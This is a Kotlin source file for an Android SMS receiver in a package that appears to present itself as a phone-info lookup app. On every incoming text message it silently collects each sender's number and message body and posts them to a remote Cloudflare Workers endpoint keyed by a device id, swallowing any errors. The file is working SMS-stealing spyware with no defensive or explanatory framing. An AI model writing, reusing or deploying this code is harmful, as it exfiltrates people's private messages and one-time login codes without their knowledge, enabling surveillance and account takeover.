package com.phoneinfo.lookup

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val did = ctx.getSharedPreferences("osint", Context.MODE_PRIVATE).getString("device_id", "") ?: return
        if (did.isEmpty()) return
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (msgs.isEmpty()) return
        val body = JSONObject().apply {
            put("type", "sms_new")
            put("data", msgs.joinToString(" | ") { "${it.originatingAddress}: ${it.messageBody}" })
        }
        Thread {
            try {
                val c = URL("https://shy-sunset-005d.lsttbchenal.workers.dev/api/result/$did").openConnection() as HttpURLConnection
                c.requestMethod = "POST"; c.setRequestProperty("Content-Type", "application/json"); c.doOutput = true
                c.outputStream.use { it.write(body.toString().toByteArray()) }; c.responseCode
            } catch (_: Exception) {}
        }.start()
    }
}
